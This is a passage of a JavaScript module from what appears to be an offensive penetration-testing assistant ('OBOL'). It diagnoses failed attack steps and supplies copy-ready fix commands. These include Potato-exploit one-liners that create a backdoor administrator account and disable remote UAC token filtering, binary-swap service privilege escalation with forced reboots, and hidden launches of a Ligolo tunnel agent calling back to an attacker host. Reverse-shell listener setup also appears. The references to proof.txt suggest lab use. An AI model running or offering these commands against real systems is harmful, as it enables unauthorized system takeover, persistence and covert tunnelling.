      var tSvcFix = t.split(/\r?\n/).filter(function (ln) {
        return !/^(?:\*?Evil-WinRM\*?\s+)?(?:PS\s+)?(?:[A-Za-z]:\\[^>]*>)?\s*powershell(?:\.exe)?\b[^\r\n]*(?:Move-Item|Copy-Item|Set-Content|\$sr=|sc\.exe\s+stop)/i.test(ln.trim());
      }).join('\n');
      if (/\[SC\]\s*(?:StartService\s+FAILED\s+(?:1056|1053)|ControlService\s+FAILED\s+1062)|An instance of the service is already running|The service has not been started\.|STATE\s*:\s*1\s+STOPPED|^[^\r\n]*Restart failed or locked/im.test(tSvcFix)) {
        var svcFixM = /(?:sc(?:\.exe)?\s+(?:stop|start|query)|SERVICE_NAME\s*:)\s*['"]?([A-Za-z0-9_.-]+)['"]?/i.exec(cmd + '\n' + t);
        var svcNameFix = svcFixM ? _safeTok(svcFixM[1], '{{service}}') : '{{service}}';
        if (/\[SC\]\s*StartService\s+FAILED\s+1053\b|service did not respond to the start or control request/i.test(tSvcFix)) {
          out.push({
            id: 'err-win-service-1053',
            title: 'Service Launched Swapped Binary (SCM Error 1053 Timeout)',
            why: 'SCM executed your non-ServiceBase binary cleanly. Check your listener immediately; if no interactive SYSTEM shell holds open (for example AV/AMSI interference), switch to Method 5 (Binary Swap - Add Admin + Reboot).',
            fixCmd: 'sc.exe query "' + svcNameFix + '"'
          });
        } else if (/(?:OpenService|ControlService|StartService)\s+FAILED\s+5\b|\bAccess is denied\b/i.test(tSvcFix)) {
          out.push({
            id: 'err-win-service-access-denied',
            title: 'Binary Swapped, Service Control Denied (FAILED 5) - Reboot Required',
            why: 'The swapped binary is in place on disk, and SCM denied stop/start rights. Confirm SeShutdownPrivilege (whoami /priv) and reboot while keeping your listener running.',
            fixCmd: 'shutdown /r /t 0'
          });
        } else if (/\[SC\]\s*ControlService\s+FAILED\s+1062\b|The service has not been started\.|STATE\s*:\s*1\s+STOPPED/i.test(tSvcFix) && !/StartService\s+FAILED\s+1056/i.test(tSvcFix)) {
          out.push({
            id: 'err-win-service-1062',
            title: 'Swapped Service Is Already STOPPED (1062) - Start Directly',
            why: 'The service already finished stopping after your binary swap. Keep your listener up and start the service directly without re-running Move-Item.',
            fixCmd: 'sc.exe start "' + svcNameFix + '"'
          });
        } else {
          out.push({
            id: 'err-win-service-1056',
            title: 'Async Stop Race (StartService FAILED 1056) - Poll Query Then Start',
            why: 'sc.exe stop returns immediately in STOP_PENDING, causing sc.exe start 15ms later to collide with the exiting process. Check sc.exe query until STOPPED, then run sc.exe start (or reboot via shutdown /r /t 0 if locked).',
            fixCmd: 'sc.exe query "' + svcNameFix + '" & sc.exe start "' + svcNameFix + '"'
          });
        }
      }
    }
    var isPotatoBlankCbErr = (/\[New Reverse Shell\]|\bSession\s+ID\s*[<[]?\d+[>\]]?|\bInteracting with session\b|\bTCPListener\(/i.test(t))
      && (/(?:^|[>\r\n])whoami[ \t]*\r?\n(?:whoami[ \t]*\r?\n)?(?:[ \t]*\r?\n)*(?:[A-Za-z]:\\[^>]*>[ \t]*|\^C|\[!\])/im.test(t)
        || ((/\b(?:PrintSpoofer(?:64|32)?|GodPotato(?:-[A-Za-z0-9_]+)?|JuicyPotato(?:NG)?|SigmaPotato|RoguePotato|SweetPotato)\b/i.test(cmd + '\n' + t) || (vals && vals.actionId === 'seimpersonate'))
          && /\|\s*N\/A\s*\||WINDOWS\s+\?\?\?/i.test(t)))
      && !/\bnt authority\\system\b/i.test(t)
      && !/\b[0-9a-f]{32}\b/i.test(t);
    if (isPotatoBlankCbErr
        || ((/\[\*\]\s*Find\s+System\s+Token\s*:\s*True\b/i.test(t) && /\[\*\]\s*process\s+start\s+with\s+pid\s+\d+\b/i.test(t)
            || /\[\+\]\s*CreateProcess\w*(?:\(\))?\s*OK\b/i.test(t))
          && !/\b(?:connect\s+to\s+\[[^\]]+\]\s+from\b|Connection\s+(?:received\s+on|from)\s+\S+|Ncat:\s*Connection\s+from|\[New\s+Reverse\s+Shell\]|Interacting\s+with\s+session|Command\s+shell\s+session\s+\d+|Microsoft\s+Windows\s+\[Version\s+[0-9.]+|Windows\s+IP\s+Configuration|The\s+command\s+completed\s+successfully\.?|Alias\s+name\s+administrators)\b/i.test(t)
          && (/(?:-e\s+[A-Za-z0-9+/=]{16,}|--revshell\b|\bnc(?:at|64)?(?:\.exe)?\b|\{\{ps_revshell_b64\}\}|listening on \[any\])/i.test(cmd + '\n' + t) || (vals && vals.actionId === 'seimpersonate')))) {
      var cbPortM = /\blistening on \[any\]\s+(\d{1,5})\b|\b(?:nc|ncat|penelope)[^\r\n]*?(?:-lv?n?p|-p)\s*(\d{1,5})\b/i.exec(cmd + '\n' + t);
      var cbPort = cbPortM ? (cbPortM[1] || cbPortM[2]) : '';
      var cbExe = /\bGodPotato\b/i.test(cmd + '\n' + t) ? 'GodPotato.exe' : 'PrintSpoofer64.exe';
      var cbFlag = cbExe === 'GodPotato.exe' ? '-cmd' : '-c';
      out.push({
        id: 'err-potato-callback',
        title: isPotatoBlankCbErr ? 'Potato Callback Returned Blank whoami / User: N/A' : 'Potato Spawned Child PID Without Landing Reverse Shell',
        why: isPotatoBlankCbErr
          ? cbExe + ' opened a raw nc64 cmd session, but child .exe binaries like whoami.exe returned blank under CreateProcessWithTokenW handles. In the open shell, try cmd.exe built-ins (echo %USERDOMAIN%\\%USERNAME% & type C:\\Users\\Administrator\\Desktop\\proof.txt) first, or use Local Admin - No Listener (hackerman) for a clean Evil-WinRM session.'
          : cbExe + ' impersonated NT AUTHORITY\\SYSTEM and started a detached child process' + (cbPort ? (' targeting port ' + cbPort) : '') + ', but no callback connected back. On Windows Defender or egress-filtered hosts, SYSTEM PowerShell -e cradles or non-443 outbound ports often drop silently. Switch to Local Admin - No Listener (hackerman) to create an Admin user without any outbound callback.',
        fixCmd: 'powershell -NoP -c "C:\\Windows\\Temp\\' + cbExe + ' ' + cbFlag + ' \'cmd /c net user hackerman 1337Hacker! /add & net localgroup administrators hackerman /add & reg add HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f\' 2>&1; if ((Get-Variable LASTEXITCODE -ValueOnly -EA 0) -eq 0) { Start-Sleep -Seconds 2; net localgroup administrators 2>&1; if (-not ((net localgroup administrators 2>&1) -match \'^\\s*(?:[^\\\\\\s]+\\\\)?hackerman\\s*$\')) { Write-Output \'OBOL_LOCAL_ADMIN_FAILED\' } } else { Write-Output \'OBOL_LOCAL_ADMIN_FAILED\' }"'
      });
    }
    var missToolFact = factsArr.find(function (f) { return f && f.state === 'supported' && f.kind === 'blocker.missing_tool' && f.value && f.value.tool; });
    if (missToolFact) {
      var mtName = _safeTok(missToolFact.value.tool, 'tool');
      out.push({ id: 'err-missing-tool', title: 'Tool Not Installed on Active Host (' + mtName + ')', why: mtName + ' is not installed or not in PATH on this host. Switch to an alternate method or pure Python 3 / native alternative.', fixCmd: '' });
    }
    if (/(?:^|\n)[^\r\n]{0,160}\b(?:strings|ilspycmd|monodis|file|objdump|readelf|nm|ldd):[^\r\n]*:\s*No such file(?:\s+or\s+directory)?\b|\bFileNotFoundException\b[^\r\n]*\/tmp\/triage\/|\bCannot open assembly\b[^\r\n]*No such file/i.test(t)) {
      out.push({
        id: 'err-triage-missing-local-bin',
        title: 'Target Binary Not Pulled to Kali /tmp/triage/ Yet',
        why: 'Offline inspection (' + (/\bilspycmd\b/i.test(cmd + '\n' + t) ? 'ilspycmd' : (/\bmonodis\b/i.test(cmd + '\n' + t) ? 'monodis' : 'strings')) + ') looked for a staged binary before it existed on Kali under /tmp/triage/. Run the Pull step (Method 1 SSH Pull, HTTP POST Pull, or Evil-WinRM download) first.',
        fixCmd: 'mkdir -p /tmp/triage && ls -la /tmp/triage/'
      });
    }
    if (hasPsSepErr) {
      if (hasKaliToolInTargetPs) {
        out.push({
          id: 'err-ps5-separator',
          title: 'Kali Command Pasted Into Evil-WinRM Target Shell',
          why: 'This is a Kali command (using ' + psSepTokFound + ') that was pasted into the Evil-WinRM target PowerShell prompt. Run it in a local (kali@kali) bash terminal instead.',
          fixCmd: kaliMisplacedRe.test(cmd) ? cmd : ''
        });
      } else {
        out.push({ id: 'err-ps5-separator', title: 'Windows PowerShell 5.1 Statement Separator Error', why: 'Windows PowerShell 5.1 does not support ' + psSepTokFound + ' as a statement separator; use ; or PowerShell try/catch blocks instead.', fixCmd: 'whoami; hostname' });
      }
    }
    if (/OSError:\s*\[Errno\s*98\]\s*Address already in use|\bbind:\s*Address already in use\b/i.test(t)) {
      var oldPortM = /\bhttp\.server\s+(\d{1,5})\b/i.exec(cmd) || /\bSimpleHTTPServer\s+(\d{1,5})\b/i.exec(cmd) || /\bport\s+(\d{1,5})\b/i.exec(t);
      var oldPort = oldPortM ? oldPortM[1] : '';
      var activeEngPorts = (OBOL.store && OBOL.store.active && OBOL.store.active() && OBOL.store.active().ports) || null;
      var portPool = ['8000', '8080', '8888', '8443', '9090'];
      var nextPort = '';
      if (activeEngPorts && activeEngPorts.lastAutoRotatedPort && activeEngPorts.lastAutoRotatedPort !== oldPort) {
        var rotEnt = activeEngPorts.entries && activeEngPorts.entries[activeEngPorts.lastAutoRotatedPort];
        if (!rotEnt || rotEnt.status === 'free' || rotEnt.status === 'closed') nextPort = activeEngPorts.lastAutoRotatedPort;
      }
      if (!nextPort) {
        for (var pi = 0; pi < portPool.length; pi++) {
          var candPt = portPool[pi];
          if (candPt === oldPort) continue;
          var pEnt = activeEngPorts && activeEngPorts.entries && activeEngPorts.entries[candPt];
          if (!pEnt || pEnt.status === 'free' || pEnt.status === 'closed') { nextPort = candPt; break; }
        }
      }
      if (!nextPort) nextPort = oldPort === '8080' ? '8888' : '8080';
      var fixedPortCmd = '';
      if (cmd && /\b(?:http\.server|SimpleHTTPServer)\b/i.test(cmd)) {
        fixedPortCmd = cmd.replace(/\b(http\.server|SimpleHTTPServer)(?:\s+\d{1,5})?\b/i, '$1 ' + nextPort);
        if (parseInt(nextPort, 10) >= 1024) {
          fixedPortCmd = fixedPortCmd.replace(/(^|[;&|(]\s*)sudo\s+(?=(?:python3?|py)\s+-m\s+(?:http\.server|SimpleHTTPServer)\b)/gi, '$1');
        }
      } else {
        fixedPortCmd = 'python3 -m http.server ' + nextPort;
      }
      out.push({
        id: 'err-port-in-use',
        title: 'Local Port Already in Use',
        why: oldPort
          ? ('Local TCP port ' + oldPort + ' is already held by another process. Retry on free port ' + nextPort + '.')
          : ('Another process already holds this local TCP port. Retry on free port ' + nextPort + '.'),
        fixCmd: fixedPortCmd
      });
    }
    if (/(?:OBOL_STAGE_B64|--directory\s+\/tmp\/obol-)/i.test(cmd) && /Command 'gcc' not found|gcc:\s*(?:command )?not found/i.test(t)) {
      out.push({
        id: 'err-kali-step-on-target',
        title: 'Kali Build/Serve Step Executed Inside Target Shell',
        why: 'Step 1 (building the staged Base64 payload or serving /tmp/obol-...) must run in a local Kali terminal rather than inside the target shell.',
        fixCmd: cmd
      });
    }
    var isKaliBuildOrServeCmd = /(?:OBOL_STAGE_B64|--directory\s+\/tmp\/obol-|\bpython3?\s+-m\s+http\.server\b)/i.test(cmd);
    var isOnHostTargetCmd = !isKaliBuildOrServeCmd && ((vals && vals.locus === 'onhost')
      || ((!vals || !vals.locus) && /(?:base64\s+-d|\/tmp\/(?:rootshell|libhax|obol-)|\/etc\/ld\.so\.preload|\bscreen\s+-D\s+-m\b)/i.test(cmd)));
    if (isOnHostTargetCmd && /\buid=\d+\(kali\)|\bS-kali\b/i.test(t)) {
      out.push({
        id: 'err-target-exploit-on-kali',
        title: 'Target Exploit Command Run in Local Kali Terminal',
        why: 'Output shows uid=...(kali) or S-kali, which means this target-side command ran in your local Kali terminal instead of the active target session.',
        fixCmd: cmd
      });
    }
    if (/share\s+['"]?(?:ADMIN|C)\$['"]?\s+is\s+not\s+writable\b|\[-\]\s*rpc_s_access_denied\b/i.test(t)) {
      out.push({ id: 'err-uac-remote-restriction', title: 'Remote UAC Token Filtering Blocked Admin Share or RPC', why: 'Non-RID-500 local administrators have administrative tokens filtered over network logons when LocalAccountTokenFilterPolicy is 0.', fixCmd: 'evil-winrm -i ' + tgt + ' -u ' + usr + " -p '{{password}}'" });
    }
    if (/Could not destroy interface:\s*operation not permitted|Tuntap IOCTL TUNSETIFF failed|failed to recreate interface:[^\r\n]*device or resource busy/i.test(t)) {
      out.push({
        id: 'ligolo-perm-recovery',
        title: 'Ligolo-ng TUN Interface Permission Denied During Auto-Recovery',
        why: 'ligolo-proxy was launched without root privileges (CAP_NET_ADMIN), so v0.9.2 failed to destroy or recreate the ligolo TUN interface during auto-recovery. Re-run ip route replace ' + resolvedSubnet + ' dev ligolo after session -> 1 -> start is active.',
        fixCmd: 'sudo ip link delete ligolo 2>/dev/null; sudo ip tuntap add user $(whoami) mode tun ligolo && sudo ip link set ligolo up && sudo env "PATH=$HOME/.local/bin:$HOME/.obol/arsenal:$PATH" ligolo-proxy -selfcert'
      });
    }
    if (/yamux:\s*keepalive failed:\s*i\/o deadline reached|Lost tunnel connection with agent\b|Recreating interface ligolo\s*\.\.\./i.test(t)) {
      var hasAgentDropped = /Agent dropped|Cleaning up stale routes|Tunnel cleaned up|(?:error:|erro\[\d+\])\s*no sessions? available|Lost tunnel connection/i.test(t);
      if (hasAgentDropped) {
        out.push({
          id: 'ligolo-keepalive-drop',
          title: 'Ligolo-ng Agent Dropped & Tunnel Session Destroyed',
          why: 'The Ligolo agent disconnected (yamux keepalive timeout, clock jump, or network drop) and cleaned up its session and kernel routes. Running ip route replace alone prints linkdown until agent.exe reconnects and the tunnel session is restarted.',
          fixCmd: 'session\nstart\nsudo ip route replace ' + resolvedSubnet + ' dev ligolo && ip route show dev ligolo'
        });
      } else {
        out.push({
          id: 'ligolo-keepalive-drop',
          title: 'Ligolo-ng Yamux Keepalive Dropped & Kernel Route Lost',
          why: 'High-rate scans (such as -p- --min-rate 5000) starve yamux keepalives, and when Ligolo v0.9.2 recreates the ligolo interface, Linux silently drops all kernel routes bound to dev ligolo.',
          fixCmd: 'sudo ip route replace ' + resolvedSubnet + ' dev ligolo && ip route show dev ligolo'
        });
      }
    }
    if (/\[\-\]\s*[A-Za-z0-9_,\s]+\s+options?\s+(?:is|are)\s+required\b|\bmissing\s+(?:the\s+following\s+)?required\s+(?:arguments?|options?):/i.test(t)) {
      out.push({
        id: 'err-missing-option',
        title: 'Tool Module Missing Required Option(s)',
        why: 'The invoked module rejected execution because one or more mandatory parameters (such as SRVHOST/SRVPORT on met_inject) were missing.',
        fixCmd: '# Use the updated Method Tab with SRVHOST/SRVPORT filled or switch to evil-winrm / nxc smb -x'
      });
    }
    if (/No connection could be made because the target machine actively refused it\s+(\d{1,3}(?:\.\d{1,3}){3}):(\d{1,5})|\bSystem\.Net\.Sockets\.SocketException\b[^\r\n]*actively refused it/i.test(t)) {
      var cbRefDocM = /actively refused it\s+(\d{1,3}(?:\.\d{1,3}){3}):(\d{1,5})/i.exec(t);
      var cbRefPort = (cbRefDocM && cbRefDocM[2]) || '443';
      var cbRefPriv = parseInt(cbRefPort, 10) < 1024;
      out.push({
        id: 'err-callback-refused',
        title: 'Reverse Shell Callback Connection Refused on :' + cbRefPort,
        why: 'The target tried to connect back to ' + ((cbRefDocM && cbRefDocM[1]) || '<pivot_or_lhost>') + ':' + cbRefPort + ' and hit TCP RST because either the Ligolo listener_add forward vanished on reconnect or the local Kali listener is not running yet.',
        fixCmd: 'listener_add --addr 0.0.0.0:' + cbRefPort + ' --to 127.0.0.1:' + cbRefPort + ' --tcp\n' + (cbRefPriv ? 'sudo ' : '') + 'penelope -U -p ' + cbRefPort
      });
    }
    if (/\b100(?:\.0+)?%\s+packet\s+loss\b|Destination Net Unreachable|\[Errno\s*111\]\s*Connection refused/i.test(t) && factsArr.some(function (f) { return f && f.kind === 'blocker.pivot_tunnel_down' && f.state === 'supported'; })) {
      out.push({
        id: 'err-pivot-tunnel-down',
        title: 'Pivot Tunnel Unreachable or Dropped',
        why: 'Traffic across the pivot failed with 100% packet loss / Destination Net Unreachable / Errno 111 on a previously reachable target. If Kali clock changed via rdate/ntp or agent.exe died, verify agent.exe on the pivot host, restart session -> start in ligolo-ng, then re-apply the route.',
        fixCmd: 'sudo ip route replace ' + resolvedSubnet + ' dev ligolo && ip route show dev ligolo'
      });
    }
    if (/ligolo-ng\s*(?:»|>>|>)\s*session[\s\S]{0,80}?error:\s*no sessions available|(?:error:|erro\[\d+\])\s*no sessions available|ligolo-ng\s*(?:»|>>|>)\s*(?:sudo|ip|nmap|export)\b[\s\S]{0,80}?(?:error:|erro\[\d+\])\s*unknown command|ligolo-ng\s*(?:»|>>|>)\s*listener_(?:add|list)\b[\s\S]{0,120}?(?:no (?:active\s+)?agent(?:\s+selected)?|(?:error:|erro\[\d+\])\s*(?:unknown command|no (?:active\s+)?(?:agent|sessions?)))/i.test(t)) {
      out.push({
        id: 'ligolo-no-session',
        title: 'Ligolo-ng Console Requires an Active Agent Session (Run session -> 1)',
        why: 'Either listener_add ran at the root ligolo-ng prompt without selecting an agent first (run session -> 1 so the prompt shows [Agent : ...] >>), session ran before Agent joined, or a Kali bash command was typed in the Ligolo console.',
        fixCmd: 'session'
      });
    }
    if (/\blistener_(?:add|list):\s*(?:command )?not found\b|(?:^|[\r\n])\s*(?:\/(?:usr\/)?bin\/)?zsh:\s*(?:\d+:\s*)?command not found:\s*listener_(?:add|list)\b|(?:^|[\r\n])\s*Command\s+['"`]listener_(?:add|list)['"`]\s+not found\b/i.test(t)) {
      var fwdRetryM = /listener_add\s+[^\r\n]+/i.exec(cmd + '\n' + t);
      out.push({
        id: 'err-ligolo-listener-shell',
        title: 'Ligolo listener_add Pasted Into Normal Kali Bash Tab',
        why: 'listener_add is an internal Ligolo-ng proxy REPL command, not a bash binary. Switch to Terminal 1 (ligolo-proxy), run session -> 1 so the prompt becomes [Agent : ...] >>, then paste listener_add.',
        fixCmd: fwdRetryM ? fwdRetryM[0].trim() : 'listener_add --addr 0.0.0.0:443 --to 127.0.0.1:443 --tcp'
      });
    }
    if (isZeroOpenBlackhole || /Cannot find device\s+"ligolo"|Error:\s*either\s+"to"\s+is duplicate,\s*or\s+"\/\d+"\s+is garbage/i.test(t)) {
      out.push({
        id: 'pivot-route-blackhole',
        title: 'Pivot Tunnel Route Missing or Blackholed (0 Open Ports Returned)',
        why: 'The target subnet route on dev ligolo is missing, malformed, or silently dropped after a TUN reset, causing -Pn Nmap probes to report hosts up with zero open ports.',
        fixCmd: 'sudo ip route replace ' + resolvedSubnet + ' dev ligolo && ip route show dev ligolo'
      });
    }
    if (/Maximum prompt length is \d+ characters|\bprompt length(?: limit)? exceeded\b|\bline too long for (?:readline|interactive prompt)\b/i.test(t)) {
      var lpPromptFix = (OBOL.ports && activeEngFix && typeof OBOL.ports.resolveLport === 'function')
        ? OBOL.ports.resolveLport(activeEngFix, (vals && vals.facts) || [], { target: tgt === '{{target}}' ? '' : tgt }).port
        : '443';
      var lpNum = parseInt(lpPromptFix, 10);
      var lpPenCmd = ((!isNaN(lpNum) && lpNum > 0 && lpNum < 1024) ? 'sudo ' : '') + 'penelope -U -p ' + (lpPromptFix || '443');
      out.push({
        id: 'err-prompt-length-limit',
        title: 'Interactive Shell Readline Rejected Long Line (335-Char Limit)',
        why: 'Penelope / readline mode rejects pasted lines longer than 335 characters on Windows shells. Relaunch Penelope with -U (penelope -U -p ' + (lpPromptFix || '443') + ') to skip Readline while keeping session logging, toggle raw/plain mode (press F12 in Penelope or use plain nc without rlwrap), or split commands into <= 300-char lines.',
        fixCmd: lpPenCmd
      });
    }
    if (/PermissionError:\s*\[Errno\s*13\]\s*Permission\s*denied:\s*['"][^'"]*\.penelope[^'"]*['"]/i.test(t)) {
      out.push({
        id: 'err-penelope-log-perms',
        title: 'Penelope Log Directory Owned by Root (~/.penelope PermissionError)',
        why: 'Earlier privileged runs (sudo penelope -p 443) created ~/.penelope session directories or logs owned by root, blocking subsequent non-sudo penelope runs.',
        fixCmd: 'sudo chown -R "$(id -un):$(id -gn)" ~/.penelope'
      });
    }
    if (_isAgentConnectMissing(t, cmd, vals)) {
      var lhostAgentFix = _safeTok(activeEngFix && activeEngFix.params && activeEngFix.params.lhost, '{{lhost}}');
      var ligPortM = /-connect\s+[^:\s]+:(\d{2,5})\b/i.exec(cmd);
      var ligPortFix = ligPortM ? ligPortM[1] : '11601';
      var agentExePath = /\.\\agent\.exe\b/i.test(cmd) ? '.\\agent.exe' : 'C:\\Windows\\Temp\\agent.exe';
      var isRemoteAdminSmb = (vals && vals.locus !== 'onhost')
        && factsArr.some(function (f) { return f && f.state !== 'refuted' && (f.kind === 'access.admin' || f.kind === 'access.system'); })
        && factsArr.some(function (f) { return f && f.state !== 'refuted' && f.kind === 'smb.authenticated'; })
        && factsArr.some(function (f) { return f && f.state !== 'refuted' && f.kind === 'credential.available' && f.value && f.value.password; });
      var detachFixCmd = isRemoteAdminSmb
        ? ("nxc smb " + tgt + " -u '" + usr + "' -p '{{password}}' -x 'set _c=" + agentExePath + " -connect " + lhostAgentFix + ":" + ligPortFix + " -ignore-cert& set _a=-connect " + lhostAgentFix + ":" + ligPortFix + " -ignore-cert& powershell -NoP -c \"if(Test-Path " + agentExePath + "){try{if(([wmiclass][string](echo Win32_Process)).Create($env:_c).ReturnValue -ne 0){throw 1}}catch{Start-Process -WindowStyle Hidden " + agentExePath + " $env:_a};Start-Sleep 1}\" & tasklist /FI \"IMAGENAME eq agent.exe\"'")
        : ("Start-Process -WindowStyle Hidden -FilePath " + agentExePath + " -ArgumentList \"-connect " + lhostAgentFix + ":" + ligPortFix + " -ignore-cert\"; Start-Sleep 2; Get-Process agent -EA 0");
      out.push({
        id: 'err-ligolo-agent-not-running',
        title: 'Ligolo Agent Process Not Running (Detached Launch Required)',
        why: 'The verification check reported INFO: No tasks are running (or no running agent process), meaning agent.exe exited on parent shell tear-down, failed to spawn inside a nested cmd /c block, or was missing/quarantined.',
        fixCmd: detachFixCmd
      });
    }
    return out;
  }
  function aggregate(outcomes) {
    outcomes = (outcomes || []).filter(Boolean);
    if (!outcomes.length) return null;
    if (outcomes.length === 1) return outcomes[0];
    var kinds = unique(outcomes.map(function (o) { return o.kind; }));
    var unresolved = outcomes.some(function (o) { return !o.conclusive; });
    return { version: 1, kind: kinds.length === 1 ? kinds[0] : 'mixed', status: unresolved ? 'unresolved' : 'complete',
      retryable: outcomes.some(function (o) { return o.retryable; }), conclusive: !unresolved, retireCommand: false, retireMove: false,
      title: kinds.length === 1 ? outcomes[0].title : 'Session contains different outcomes',
      summary: outcomes.slice(0, 5).map(function (o, i) { return (i + 1) + '. ' + o.title; }).join(' ') + (outcomes.length > 5 ? ' ' + (outcomes.length - 5) + ' additional command outcomes are recorded individually.' : ''),
      detail: 'Each command keeps its own outcome, context, evidence, and retry status. A session-wide label does not replace those individual results.',
      established: unique([].concat.apply([], outcomes.map(function (o) { return o.established || []; }))),
      unresolved: unresolved ? ['One or more commands need review, repair, or additional output.'] : [], next: unresolved ? 'review' : 'continue',
      context: {}, outcomes: outcomes };
  }
  function describe(outcome) { return outcome ? outcome.title + '. ' + outcome.summary : 'Output saved. Review the recorded observations and context.'; }
  function render(outcome) {
    if (!outcome) return '';
    var c = outcome.context || {}, context = [c.target, c.principal, c.service, c.locus].filter(Boolean).join(' / ');
    var nextLabels = { review: 'Review the saved output and context; this attempt remains available.', repair: 'Resolve the reported prerequisite, then retry this attempt.', 'alternate-context': 'Review this specific denial and choose another relevant identity, service, or operation.', continue: 'Review the recorded evidence and the refreshed recommendations.' };
    var routing = outcome.routing || {}, forced = routing.mode === 'forced' ? '<div class="ev-hint outcome-routing">Explicit filing destination: ' + esc(routing.target)
      + (routing.sourceTargets && routing.sourceTargets.length ? '. Original output names: ' + routing.sourceTargets.map(esc).join(', ') : '') + '.</div>' : '';
    var diagHtml = '';
    if (outcome.errorFixes && outcome.errorFixes.length) {
      diagHtml += '<div class="outcome-triage-list">' + outcome.errorFixes.map(function (ef) {
        return '<div class="outcome-triage-card outcome-triage-err">'
          + '<div class="ot-head"><span class="ot-badge ot-badge-err">Error Diagnosis</span> <strong>' + esc(ef.title) + '</strong></div>'
          + '<p class="ot-why">' + esc(ef.why) + '</p>'
          + (ef.fixCmd ? '<div class="ot-cmd"><code>' + esc(ef.fixCmd) + '</code><button type="button" class="btn-copy" data-copy="' + esc(ef.fixCmd) + '">Copy Fix</button></div>' : '')
          + '</div>';
      }).join('') + '</div>';
    }
    if (outcome.baselines && outcome.baselines.length) {
      diagHtml += '<div class="outcome-triage-list">' + outcome.baselines.map(function (bl) {
        return '<div class="outcome-triage-card outcome-triage-base">'
          + '<div class="ot-head"><span class="ot-badge ot-badge-base">' + esc(bl.verdict || 'Benign Baseline') + '</span> <strong>' + esc(bl.title) + '</strong></div>'
          + '<p class="ot-why">' + esc(bl.detail) + '</p>'
          + '<p class="ot-next"><strong>Next Step:</strong> ' + esc(bl.next) + '</p>'
          + '</div>';
      }).join('') + '</div>';
    }
    return '<div class="outcome-receipt" data-outcome="' + esc(outcome.kind) + '" data-outcome-status="' + esc(outcome.status) + '" role="status">'
      + '<strong>' + esc(outcome.title) + '</strong>' + (context ? '<div class="ev-hint outcome-context">' + esc(context) + '</div>' : '')
      + forced
      + '<p>' + esc(outcome.summary) + '</p><p>' + esc(outcome.detail) + '</p>'
      + (outcome.observed && outcome.observed.length ? '<ul class="outcome-observed">' + outcome.observed.map(function (message) { return '<li>' + esc(message) + '</li>'; }).join('') + '</ul>' : '')
      + diagHtml
      + '<div class="ev-hint outcome-next">' + esc(nextLabels[outcome.next] || nextLabels.review) + '</div></div>';
  }
  OBOL.outcomes = { classify: classify, completion: completion, aggregate: aggregate, snapshot: snapshot, describe: describe, render: render, alreadyKnown: alreadyKnown };
})(typeof globalThis !== 'undefined' ? globalThis : this);
